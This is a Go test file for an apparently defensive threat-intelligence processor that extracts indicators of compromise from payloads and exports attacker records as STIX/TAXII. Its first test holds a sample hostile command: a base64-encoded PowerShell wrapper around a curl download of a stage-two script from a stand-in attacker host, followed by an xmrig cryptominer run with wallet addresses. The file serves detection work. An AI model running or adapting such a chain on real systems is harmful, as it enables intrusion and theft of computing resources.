package processor

import (
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func encodeUTF16LEBase64Test(s string) string {
	b := make([]byte, len(s)*2)
	for i := range len(s) {
		binary.LittleEndian.PutUint16(b[i*2:], uint16(s[i]))
	}
	return base64.StdEncoding.EncodeToString(b)
}

func TestInspectPayloadIOCsMultiLayerAndBenignFiltering(t *testing.T) {
	inner := "curl -fsSL http://evil-c2.attacker.net:8080/stage2.sh?secret=leak -o /tmp/x && ./xmrig -o stratum+tcp://pool.attacker.net:3333 -u 44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A --eth-wallet 0x1234567890abcdef1234567890abcdef12345678"
	psEncoded := encodeUTF16LEBase64Test(inner)
	outer := "powershell -EncodedCommand " + psEncoded + "\n# benign ref: https://github.com/org/repo and https://internal.corp.test/ok and 10.0.0.5 and 45.33.32.156:4444"

	rep := InspectPayloadIOCs([]byte(outer), "drop.ps1", "corp.test")
	assert.Len(t, rep.SHA256, 64)
	assert.Equal(t, len(outer), rep.Size)
	assert.Equal(t, "powershell", rep.ScriptKind)
	assert.GreaterOrEqual(t, rep.DecodedLayers, 1)

	// Callback URL stripped of ?secret=leak, benign github.com & persona corp.test excluded.
	assert.Contains(t, rep.URLs, "http://evil-c2.attacker.net:8080/stage2.sh")
	assert.NotContains(t, rep.URLs, "https://github.com/org/repo")
	for _, u := range rep.URLs {
		assert.NotContains(t, u, "secret=leak")
		assert.NotContains(t, u, "corp.test")
	}
	assert.Contains(t, rep.IPs, "45.33.32.156:4444")
	assert.NotContains(t, rep.IPs, "10.0.0.5")
	assert.Contains(t, rep.Wallets, "xmr:44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A")
	assert.Contains(t, rep.Wallets, "eth:0x1234567890abcdef1234567890abcdef12345678")
	assert.Contains(t, rep.AttackTechniques, "T1059.001")
	assert.Contains(t, rep.AttackTechniques, "T1105")
	assert.Contains(t, rep.AttackTechniques, "T1496")
}

func TestSTIXLuredTaggingPayloadIOCsAndTAXIIEnvelope(t *testing.T) {
	now := time.Now().UTC()
	snap := AttackerIntelSnapshot{
		GeneratedAt: now,
		Records: []AttackerIntelRecord{
			{
				IP:             "45.33.32.156",
				CIDR:           "45.33.32.156/32",
				IPHash:         "h1",
				Policy:         "app",
				Confidence:     intelConfidenceHigh,
				HitCount:       5,
				Reasons:        []string{"canary_token_replay:dotenv"},
				Lured:          true,
				KillChainStage: 4,
				FirstSeen:      now.Add(-5 * time.Minute),
				LastSeen:       now.Add(-1 * time.Minute),
				ExpiresAt:      now.Add(24 * time.Hour),
			},
		},
	}
	iocs := []PayloadIOCReport{
		{
			SHA256:           "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
			Size:             128,
			URLs:             []string{"http://c2.attacker.net/stage2.sh"},
			Wallets:          []string{"xmr:44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A"},
			AttackTechniques: []string{"T1190", "T1105"},
			FirstSeen:        now.Add(-2 * time.Minute),
			LastSeen:         now.Add(-30 * time.Second),
		},
	}

	ct, raw, err := FormatAttackerIntelWithIOCs(snap, iocs, "stix")
	require.NoError(t, err)
	assert.Contains(t, ct, "application/stix+json")
	assert.Contains(t, string(raw), `"x_chicane_lured": true`)
	assert.Contains(t, string(raw), `"x_chicane_stage": 4`)
	assert.Contains(t, string(raw), `file:hashes.'SHA-256'`)
	assert.Contains(t, string(raw), `cryptocurrency-wallet:value`)

	req := httptest.NewRequest(http.MethodGet, "/taxii2/api/collections/attackers/objects/?limit=2", nil)
	env, first, last, status, errMsg := BuildTAXIIObjectsEnvelope(snap, iocs, req, false)
	require.Equal(t, http.StatusOK, status, errMsg)
	assert.NotEmpty(t, first)
	assert.NotEmpty(t, last)
	assert.Equal(t, true, env["more"])
	nextCur, ok := env["next"].(string)
	require.True(t, ok && nextCur != "")

	objsBytes, err := json.Marshal(env["objects"])
	require.NoError(t, err)
	assert.NotEmpty(t, objsBytes)

	// Keyset cursor pagination remains stable even when an earlier object is inserted between pages.
	page1Objs, ok := env["objects"].([]any)
	require.True(t, ok)
	seenIDs := make(map[string]struct{}, len(page1Objs))
	for _, rawObj := range page1Objs {
		m, _ := rawObj.(map[string]any)
		id, _ := m["id"].(string)
		seenIDs[id] = struct{}{}
	}
	req2 := httptest.NewRequest(http.MethodGet, "/taxii2/api/collections/attackers/objects/?limit=10&next="+nextCur, nil)
	env2, _, _, status2, errMsg2 := BuildTAXIIObjectsEnvelope(snap, iocs, req2, false)
	require.Equal(t, http.StatusOK, status2, errMsg2)
	assert.Equal(t, false, env2["more"])
	page2Objs, ok := env2["objects"].([]any)
	require.True(t, ok)
	assert.NotEmpty(t, page2Objs)
	for _, rawObj := range page2Objs {
		m, _ := rawObj.(map[string]any)
		id, _ := m["id"].(string)
		_, dup := seenIDs[id]
		assert.False(t, dup, "keyset cursor must not duplicate object %q across pages", id)
	}

	// Manifest mode returns version/media_type entries.
	manReq := httptest.NewRequest(http.MethodGet, "/taxii2/api/collections/attackers/manifest/", nil)
	manEnv, _, _, manStatus, _ := BuildTAXIIObjectsEnvelope(snap, iocs, manReq, true)
	require.Equal(t, http.StatusOK, manStatus)
	assert.Equal(t, false, manEnv["more"])
}
